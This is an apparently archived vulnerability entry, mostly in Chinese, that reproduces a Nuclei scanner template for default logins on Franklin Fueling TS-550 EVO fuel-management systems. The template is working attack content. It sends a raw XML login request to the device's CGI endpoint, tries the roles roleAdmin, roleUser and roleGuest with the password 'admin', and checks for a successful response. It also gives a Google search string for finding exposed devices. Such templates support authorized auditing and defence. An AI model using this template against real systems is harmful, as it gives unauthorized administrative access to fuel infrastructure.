---
title: 'franklin-fueling-default-login: Franklin Fueling System - Default Login'
cve: ''
severity: 高危
type: ''
vendor: franklinfueling
product: Franklin Fueling System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/franklin-fueling-default-login.yaml
biupoc_url: https://poc.biu.life/ti/82Ywykgc8ARnQ0UR8X0JOD4P0oAz_2_tHJrWNVCWoVpAY6R7HmUgAQCZju-vwuVvjUPH7ieIDh-4vFlBX8Z_JGbv_DZiITX6jcE_ZTs8
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/franklin-fueling-default-login.yaml
- https://www.exploit-db.com/exploits/51382
- https://westechequipment.com/images/literature/Franklin_T550ED_FuelManSystem_ProgramGuide.pdf
- https://franklinfueling.com/media/336546/000-2171rb_ts-550_5000evo-operators-guide.pdf
- https://support.petrodatasync.com/article/70-connect-atg-frankin-evo
- https://www.franklinfueling.com/en/products/fuel-management-systems/remote-fuel-monitoring/ffs-pro-connect/
---

# franklin-fueling-default-login: Franklin Fueling System - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/82Ywykgc8ARnQ0UR8X0JOD4P0oAz_2_tHJrWNVCWoVpAY6R7HmUgAQCZju-vwuVvjUPH7ieIDh-4vFlBX8Z_JGbv_DZiITX6jcE_ZTs8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Franklin Fueling System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A default password vulnerability refers to a security flaw that arises when a system or device is shipped or set up with a pre-configured, default password that is commonly known or easily guessable.

## PoC

```yaml
id: franklin-fueling-default-login

info:
  name: Franklin Fueling System - Default Login
  author: r3Y3r53
  severity: high
  description: |
    A default password vulnerability refers to a security flaw that arises when a system or device is shipped or set up with a pre-configured, default password that is commonly known or easily guessable.
  reference:
    - https://www.exploitalert.com/view-details.html?id=39466
  classification:
    cpe: cpe:2.3:o:franklinfueling:ts-550_evo_firmware:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: franklinfueling
    product: ts-550_evo_firmware
    google-query: inurl:"relay_status.html"
  tags: default-login,franklin,vuln

http:
  - raw:
      - |
        POST /21408623/cgi-bin/tsaws.cgi HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/xml

        <TSA_REQUEST_LIST PASSWORD="{{password}}"><TSA_REQUEST COMMAND="cmdWebCheckRole" ROLE="{{username}}"/></TSA_REQUEST_LIST>

    attack: pitchfork
    payloads:
      username:
        - roleAdmin
        - roleUser
        - roleGuest
      password:
        - admin
    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "text/xml")'
          - 'contains(body, "</TSA_RESPONSE_LIST>")'
          - 'contains(body, "roleAdmin") || contains(body, "roleUser") || contains(body, "roleGuest")'
        condition: and
# digest: 490a00463044022068d318d2e176cb0ecd3c78f8e6a9462484be7d0babd2a45710fcf31b06f214d8022066ab0d4b00561f61d9a95d07fac14401e34a0b09fab68ddf89f5a2e10aa41d2c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_franklin-fueling-default-login-franklin-fueling-system-default-login.yaml`](../../pocs/2025/2025_franklin-fueling-default-login-franklin-fueling-system-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/franklin-fueling-default-login.yaml
- https://www.exploit-db.com/exploits/51382
- https://westechequipment.com/images/literature/Franklin_T550ED_FuelManSystem_ProgramGuide.pdf
- https://franklinfueling.com/media/336546/000-2171rb_ts-550_5000evo-operators-guide.pdf
- https://support.petrodatasync.com/article/70-connect-atg-frankin-evo
- https://www.franklinfueling.com/en/products/fuel-management-systems/remote-fuel-monitoring/ffs-pro-connect/
